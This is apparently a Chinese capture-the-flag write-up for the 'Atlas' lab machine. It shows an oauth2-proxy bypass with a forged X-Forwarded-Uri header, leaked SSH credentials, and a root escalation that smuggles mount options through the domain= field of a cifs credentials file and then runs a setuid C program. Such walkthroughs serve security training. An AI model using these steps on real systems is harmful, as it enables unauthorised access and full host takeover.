> 来源：MazeSec
>
> 靶机ID：786
>
> 难度：Medium
>
> 靶机作者：Sublarge
>
> 宿主：`192.168.205.128`
>
> 靶机：`192.168.205.157`
>
> 辅助AI：deepseek-v4.1-flash
>
> 修订于 2026-11-27
>
> **引用与致谢**：本文的协议分析、POC 与利用思路参考了以下公开资料，特此致谢：
>
> - OAuth2 Proxy 配置文档：[OAuth2 Proxy Configuration](https://oauth2-proxy.github.io/oauth2-proxy/configuration/overview)
> - OpenID Connect Core：[OpenID Connect Core 1.0](https://openid.net/specs/openid-connect-core-1_0.html)
> - cifs-utils 挂载选项：[mount.cifs(8)](https://www.samba.org/~ab/output/htmldocs/manpages-3/mount.cifs.8.html)
> - CIFS 客户端挂载参数：[CIFS Kernel Module Options](https://www.kernel.org/doc/html/latest/filesystems/cifs/cifsroot.html)
> - Samba `force user` / `valid users`：[smb.conf(5)](https://www.samba.org/samba/docs/current/man-html/smb.conf.5.html)

## Flag

| Flag | 值                                            | 位置                                                         |
| ---- | --------------------------------------------- | ------------------------------------------------------------ |
| user | `flag{user-d2190c9371d973135d46c87535934138}` | `svc-ops` 的 `/home/svc-ops/user.txt`                        |
| root | `flag{root-e58c8080e7be7b8344d5855e6011b6cd}` | 靶机 `Atlas` 的 `/root/root.txt`，由 root 权限的 `atlas-backup` 代理读取 |

## 攻击链

```text
192.168.205.157
│
├─ 22/tcp  OpenSSH 10.5
├─ 80/tcp  Apache 2.4.68 (Unix)
│    └─ atlas.dsz 虚拟主机
│         ├─ /sso/  → 127.0.0.1:5555  AtlasIDP（自研 OIDC）
│         └─ /      → 127.0.0.1:4180  oauth2-proxy 7.15.2 → 127.0.0.1:9000 AtlasOps
│
├─ oauth2-proxy 免认证绕过（X-Forwarded-Uri 头）
│    └─ 控制台页面泄露 break-glass 凭据 svc-ops:Atlas-Ops-2026!
│         └─ SSH 登录 → user flag
│
└─ /opt/atlas/backup-agent.py（root 每 10s 执行）
     ├─ mount.cifs 读取 /home/svc-ops/.smbcredentials
     ├─ domain= 值未转义 → 逗号注入挂载选项
     ├─ uid=0,gid=0,file_mode=04755 → 挂载内文件变成 root 属主 + SUID
     └─ 静态 SUID 程序执行 → root → root flag
```

---

# 信息收集与端口探测

先确认目标在线，然后全端口扫一遍：

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ nmap -n -Pn -p- --min-rate 3000 -T4 192.168.205.157 -oN nmap_all.txt
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-27 21:04 +0800
Nmap scan report for 192.168.205.157
Host is up (0.0025s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:67:D3:88 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 5.27 seconds
```

只有 22 和 80。做服务识别：

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ nmap -n -Pn -p22,80 -sV -sC 192.168.205.157
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-27 21:04 +0800
Nmap scan report for 192.168.205.157
Host is up (0.00048s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.5 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68 ((Unix))
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: Apache/2.4.68 (Unix)
|_http-title: Did not follow redirect to http://atlas.dsz/sso/authorize?approval_prompt=force&client_id=atlas-console&redirect_uri=http%3A%2F%2Fatlas.dsz%2Foauth2%2Fcallback&response_type=code&scope=openid+email+profile&state=BDc_Lk-fvOVx7Oasp3zFeJ7C0DGWxuwDGVve9qfqKPA%3A%2F
MAC Address: 08:00:27:67:D3:88 (Oracle VirtualBox virtual NIC)
```

80 端口上，没通过认证的路径一律 302 到 `http://atlas.dsz/sso/authorize?...`。这里有两个信息点：

1. 站点依赖域名 `atlas.dsz`，本机 DNS 不解析，需要在 `/etc/hosts` 里补一条；
2. `redirect_uri` 是 `http://atlas.dsz/oauth2/callback`，说明前面挂的是 **oauth2-proxy**。

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ echo "192.168.205.157 atlas.dsz" | sudo tee -a /etc/hosts
```

---

# 架构识别：三层代理

访问根路径拿到 302，但不同路径的 `Server` 头不一样，说明后面是不同的后端：

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ for p in / /health /ping /ready /robots.txt /sso/health /sso/jwks.json /oauth2/auth; do
  printf "%-18s " "$p"
  curl -s -o /dev/null -D- -m 6 -H "Host: atlas.dsz" "http://192.168.205.157$p" \
    | grep -i "^server:" | tr -d '\r'
done
/                  Server: Apache/2.4.68 (Unix)
/health            Server: AtlasOps/2.3 Python/3.14.8
/ping              Server: Apache/2.4.68 (Unix)
/ready             Server: Apache/2.4.68 (Unix)
/robots.txt        Server: Apache/2.4.68 (Unix)
/sso/health        Server: AtlasIDP/1.4 Python/3.14.8
/sso/jwks.json     Server: AtlasIDP/1.4 Python/3.14.8
/oauth2/auth       Server: Apache/2.4.68 (Unix)
```

再看 `/oauth2/callback` 报错页的页脚，直接写着 oauth2-proxy 的版本：

```text
Secured with OAuth2 Proxy version 7.15.2
```

结合登录后从靶机上看到的监听端口，整体架构就清楚了：

```text
80  Apache (atlas.dsz)
     ├─ /sso/  → 127.0.0.1:5555   AtlasIDP    (uid atlas)
     └─ /      → 127.0.0.1:4180   oauth2-proxy (uid oauth2proxy)
                    └─ upstream → 127.0.0.1:9000  AtlasOps (uid atlas)
```

`/sso/` 由 Apache 直接转给 AtlasIDP，根本不经过 oauth2-proxy；剩下的路径才交给 oauth2-proxy 处理。其中 `/ping`、`/ready`、`/robots.txt` 是 oauth2-proxy 自带的端点（分别回 `OK`、`OK`、`User-agent: *` + `Disallow: /`），不走上游；`/oauth2/static/*`、`/oauth2/sign_in` 这类它自己的路径本来也不鉴权。真正需要登录的是 `/`、`/console`、`/admin` 这些业务路径。`/health` 同样在代理后面，但被 `skip_auth_routes` 放行，请求直接打到了上游 AtlasOps。

> 这里走了不少弯路：先按 OIDC 常规打法试了 JWT `alg:none` 与 HS256 公钥当密钥、`client_secret` 字典探测、登录处 SQLi 与时间盲注、`redirect_uri` 严格白名单绕过、`_atlas_sso_csrf` cookie 的 HMAC 密钥爆破（30 万字典未命中），全部失败（JWT 与 OIDC 相关规范见 [OpenID Connect Core 1.0](https://openid.net/specs/openid-connect-core-1_0.html)）。Auth 侧的实现是严密的，问题不在协议而在代理层的配置。

---

# oauth2-proxy 免认证绕过

oauth2-proxy 的 [`skip_auth_routes`](https://oauth2-proxy.github.io/oauth2-proxy/configuration/overview) 是拿来给健康检查放行的。靶机上的 `/etc/atlas/oauth2-proxy.cfg` 里相关部分是这样：

```toml
reverse_proxy = true
upstreams = ["http://127.0.0.1:9000/"]
skip_auth_routes = ["^/health$"]
```

`reverse_proxy = true` 是前提——只有打开它，代理才会去信任 `X-Forwarded-*` 这一组头。另外 `/ping`、`/ready` 并不在放行列表里，它们是 oauth2-proxy 自带的探活端点，本来就不需要鉴权。

问题在于它判断「当前请求路径」时，会优先采用客户端可控的 `X-Forwarded-Uri` 头，而**真正转发给上游的仍然是 URL 里的原始路径**。两者不一致时，就出现「按 `/health` 放行、实际访问 `/console`」的效果。前面那层 Apache 只补了一条 `RequestHeader set X-Forwarded-Proto "http"`，并不会清理或覆盖客户端送进来的 `X-Forwarded-Uri`，所以这个头能原样带进代理（`reverse_proxy` 与转发头的行为见 [oauth2-proxy 配置文档](https://oauth2-proxy.github.io/oauth2-proxy/configuration/overview)）。

只有 `X-Forwarded-Uri` 这一个头有效，换成 `X-Original-URL`、`X-Forwarded-Path` 都不行；值也得精确等于 `/health`，写成 `/healthz` 一样会被拦下来。除了 `/console`，`/` 和 `/admin` 也能用同样的方法打开。

先看正常访问：

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ curl -s -o /dev/null -w "%{http_code} -> %{redirect_url}\n" \
    -H "Host: atlas.dsz" http://192.168.205.157/console
302 -> http://atlas.dsz/sso/authorize?approval_prompt=force&client_id=atlas-console&redirect_uri=http%3A%2F%2Fatlas.dsz%2Foauth2%2Fcallback&response_type=code&scope=openid+email+profile&state=0OQdAqJrla8gzOEkLg_opoeqQITwissrE0cGeyOgoak%3A%2Fconsole
```

加上伪造头：

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ curl -s -o console.html -w "%{http_code} %{size_download}\n" \
    -H "Host: atlas.dsz" \
    -H "X-Forwarded-Uri: /health" \
    http://192.168.205.157/console
200 3198
```

直接 200 拿到了 `Atlas Operations` 控制台。页面里的 `Local operator` 卡片就是 break-glass 凭据：

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ grep -A2 -B2 "svc-ops\|Atlas-Ops" console.html | sed 's/^[[:space:]]*//' | grep -v '^$'
<table class="kv">
<tr><th>account</th><td><code>svc-ops</code></td></tr>
<tr><th>password</th><td><code>Atlas-Ops-2026!</code></td></tr>
<tr><th>host</th><td><code>relay-01</code></td></tr>
</table>
--
<tr><th>share</th><td><code>//127.0.0.1/atlas-backup</code></td></tr>
<tr><th>mount</th><td><code>/mnt/atlas-backup</code></td></tr>
<tr><th>credentials</th><td><code>/home/svc-ops/.smbcredentials</code></td></tr>
<tr><th>agent</th><td><code>atlas-backup</code> · root · 10s</td></tr>
</table>
--
<li><span>01:52</span> operator svc-ops rotated SMB credentials</li>
```

同一页面上还写明了提权线索：`Nightly backup` 卡片里，root 每 10 秒跑一次的备份代理会**重新读取**操作员凭据文件。顺带一提，卡片里的 `relay-01` 只是页面写死的展示值，靶机真实 hostname 是 `Atlas`，别被带偏。

---

# 立足点：svc-ops → user flag

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ sshpass -p 'Atlas-Ops-2026!' ssh -o StrictHostKeyChecking=no svc-ops@192.168.205.157
svc-ops@Atlas:~$ id; hostname
uid=1001(svc-ops) gid=1001(svc-ops) groups=1001(svc-ops)
Atlas

svc-ops@Atlas:~$ cat ~/user.txt
flag{user-d2190c9371d973135d46c87535934138}
```

顺手确认环境和凭据文件：

```bash
svc-ops@Atlas:~$ uname -a
Linux Atlas 7.2.11-0-stable #1-Alpine SMP PREEMPT_DYNAMIC 2026-10-16 14:25:05 x86_64 Linux

svc-ops@Atlas:~$ cat ~/.smbcredentials
username=svc-backup
password=SMB-Backup-2026!

svc-ops@Atlas:~$ ls -la ~
-rw-------    1 svc-ops  svc-ops         46 Nov 27 20:49 .smbcredentials
-rw-r-----    1 svc-ops  svc-ops         44 Oct 18 12:42 user.txt
```

`.smbcredentials` 属于 `svc-ops` 且 `0600`，即完全由当前用户控制——这正是提权的入口。

---

# 本地枚举：找到 root 的备份代理

```bash
svc-ops@Atlas:~$ ps aux | grep -iE "atlas|samba|smbd|oauth"
root  2205 /sbin/udhcpc -b -R -p /var/run/udhcpc.eth0.pid -i eth0 -x hostname:Atlas
atlas 2485 /usr/bin/python3 /opt/atlas/app/app.py
root  2507 /usr/sbin/smbd -D
root  2513 {smbd-notifyd} /usr/sbin/smbd -D
root  2514 {smbd-cleanupd} /usr/sbin/smbd -D
root  2535 /usr/bin/python3 /opt/atlas/backup-agent.py
atlas 2555 /usr/bin/python3 /opt/atlas/idp/idp.py
oauth2pr 2607 /usr/bin/oauth2-proxy --config=/etc/atlas/oauth2-proxy.cfg
svc-back 2621 {smbd[127.0.0.1]} /usr/sbin/smbd -D
```

`backup-agent.py` 是 root 跑的，而且是 `0644`，可以直接读：

```bash
svc-ops@Atlas:~$ cat /opt/atlas/backup-agent.py
#!/usr/bin/env python3
import os
import pwd
import subprocess
import time

CRED = "/home/svc-ops/.smbcredentials"
MOUNT = "/mnt/atlas-backup"
SHARE = "//127.0.0.1/atlas-backup"
LOG = "/var/log/atlas-backup.log"

def log(msg):
    with open(LOG, "a") as fh:
        fh.write("%s %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), msg))


def run(cmd):
    return subprocess.run(cmd, capture_output=True, text=True, timeout=60)

def main():
    log("atlas-backup agent started")
    while True:
        try:
            run(["/bin/umount", MOUNT])
            os.makedirs(MOUNT, exist_ok=True)
            pw = pwd.getpwnam("svc-ops")
            opts = "credentials=%s,uid=%d,gid=%d,vers=3.0" % (CRED, pw.pw_uid, pw.pw_gid)
            res = run(["/usr/sbin/mount.cifs", SHARE, MOUNT, "-o", opts])
            log("mount rc=%d out=%r err=%r" % (res.returncode, res.stdout.strip(), res.stderr.strip()))
        except Exception as exc:
            log("error: %s" % exc)
        time.sleep(10)


if __name__ == "__main__":
    main()
```

要点：

- `subprocess.run` 用列表传参，没有 shell 拼接，`MOUNT`/`SHARE` 也是常量，没有直接命令注入；
- 唯一可控输入是 `credentials=` 指向的那个文件；
- 每 10 秒 `umount` + 重新 `mount.cifs`，改文件后下一轮就生效。

共享是 Samba 的 `/srv/atlas-backup`，`force user = svc-backup`，`read only = no`（参数含义见 [smb.conf(5)](https://www.samba.org/samba/docs/current/man-html/smb.conf.5.html)）：

```bash
svc-ops@Atlas:~$ cat /etc/samba/smb.conf
[global]
   workgroup = WORKGROUP
   server role = standalone server
   map to guest = never
   server min protocol = SMB2
   disable netbios = yes
   smb ports = 445
   bind interfaces only = yes
   interfaces = 127.0.0.1
   log file = /var/log/samba/log.%m
   max log size = 1000

[atlas-backup]
   path = /srv/atlas-backup
   browseable = no
   read only = no
   valid users = svc-backup
   force user = svc-backup
   create mask = 0644
   directory mask = 0755
```

---

# mount.cifs 凭据文件选项注入

先看正常挂载时的选项：

```bash
svc-ops@Atlas:~$ grep atlas-backup /proc/mounts | tr "," "\n" | grep -E "uid|mode"
uid=1001
forceuid
file_mode=0755
dir_mode=0755
```

`credentials=` 文件里能放的键只有 `username` / `password` / `domain`（见 [mount.cifs(8)](https://www.samba.org/~ab/output/htmldocs/manpages-3/mount.cifs.8.html)），但 cifs-utils 在把这些值拼进挂载选项串时**没有对 `domain` 做转义**。也就是说 `domain` 值里的逗号会被后续的选项解析器当成参数分隔符，从而把任意挂载选项带进去。

由于注入的选项排在 agent 硬编码的 `uid=1001,gid=1001` **之后**，按「后者覆盖前者」的规则，可以把它顶掉：

```bash
svc-ops@Atlas:~$ printf "username=svc-backup\npassword=SMB-Backup-2026!\ndomain=WORKGROUP,uid=0,gid=0,file_mode=04755,dir_mode=0777\n" > ~/.smbcredentials
svc-ops@Atlas:~$ sleep 13
svc-ops@Atlas:~$ grep atlas-backup /proc/mounts | tr "," "\n" | grep -E "uid|gid|mode"
uid=0
forceuid
gid=0
forcegid
file_mode=04755
dir_mode=0777
```

挂载点里的所有文件立刻变成 root 属主、`4755`：

```bash
svc-ops@Atlas:~$ ls -lan /mnt/atlas-backup/
drwxrwxrwx    2 0        0                0 Nov 27 21:01 .
-rwsr-xr-x    1 0        0               29 Oct 18 12:42 README
```

> **踩坑记录 1**：`file_mode` / `dir_mode` 是按 **base-0** 解析的（挂载参数语义见 [CIFS 内核挂载选项](https://www.kernel.org/doc/html/latest/filesystems/cifs/cifsroot.html)）。直接写 `file_mode=4755` 会被当成十进制 4755（即八进制 `0o11223`），最终得到 `-w--w--wt` 这种既读不了也执行不了的怪权限。必须写 `04755`（带前导 0）才会被识别成八进制。
>
> **踩坑记录 2**：把注入写进 `password=` 会导致认证直接失败，因为密码是按字面值使用的，不会拆逗号。`domain=` 才是合适的载体——`WORKGROUP` 保留在逗号前，认证照常通过。
>
> **踩坑记录 3**：注入成功后挂载里的文件已经是 root 属主、`4755`，但**直接复制 `/bin/sh` 过来执行拿不到 root**：SUID 只抬 `euid`，`ruid` 还是 1001，busybox 启动时发现 `euid != ruid` 会主动把权限降回去，`id` 出来还是 `uid=1001(svc-ops)`。至于把 busybox 改名拷进去（比如叫 `bb`）报 `applet not found`，那是另一回事——busybox 靠 `argv[0]` 分发 applet，名字对不上自然找不到。所以这里得自带一个会自己 `setuid(0)` 的静态程序。

---

# 提权到 root

写一个静态链接的小程序，`setuid(0)` 之后执行命令：

```c
#include <unistd.h>
#include <stdlib.h>
int main(void){ setgid(0); setuid(0); system("id; cat /root/root.txt"); return 0; }
```

以 root 身份调 `setuid(0)` 会同时把 `ruid` 也设成 0，后面 `system()` 起的 `sh` 就不会再降权，踩坑记录 3 那个坑自然绕开。

本地编译并上传：

```bash
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ gcc -static -O2 -o pwn pwn.c
┌──(kali㉿kali)-[/home/kali/work/157]
└─$ sshpass -p 'Atlas-Ops-2026!' scp pwn svc-ops@192.168.205.157:/tmp/pwn
```

放进挂载点，它立刻带上 root 属主与 SUID：

```bash
svc-ops@Atlas:~$ cp /tmp/pwn /mnt/atlas-backup/pwn
svc-ops@Atlas:~$ ls -lan /mnt/atlas-backup/pwn
-rwsr-xr-x    1 0        0           779680 Nov 27 21:05 /mnt/atlas-backup/pwn
```

执行：

```bash
svc-ops@Atlas:~$ /mnt/atlas-backup/pwn
uid=0(root) gid=0(root) groups=1001(svc-ops)
flag{root-e58c8080e7be7b8344d5855e6011b6cd}
```

root flag 到手，位置是 `/root/root.txt`。

---

# 收尾

利用过程中修改了 `~/.smbcredentials`，测试完要还原，否则备份代理会一直以错误参数挂载：

```bash
svc-ops@Atlas:~$ printf "username=svc-backup\npassword=SMB-Backup-2026!\n" > ~/.smbcredentials
svc-ops@Atlas:~$ rm -f /mnt/atlas-backup/pwn /tmp/pwn
svc-ops@Atlas:~$ sleep 13
svc-ops@Atlas:~$ grep atlas-backup /proc/mounts | tr "," "\n" | grep -E "uid|mode"
uid=1001
forceuid
file_mode=0755
dir_mode=0755
```

挂载选项回到 `uid=1001/0755`，共享目录只剩原始的 `README`。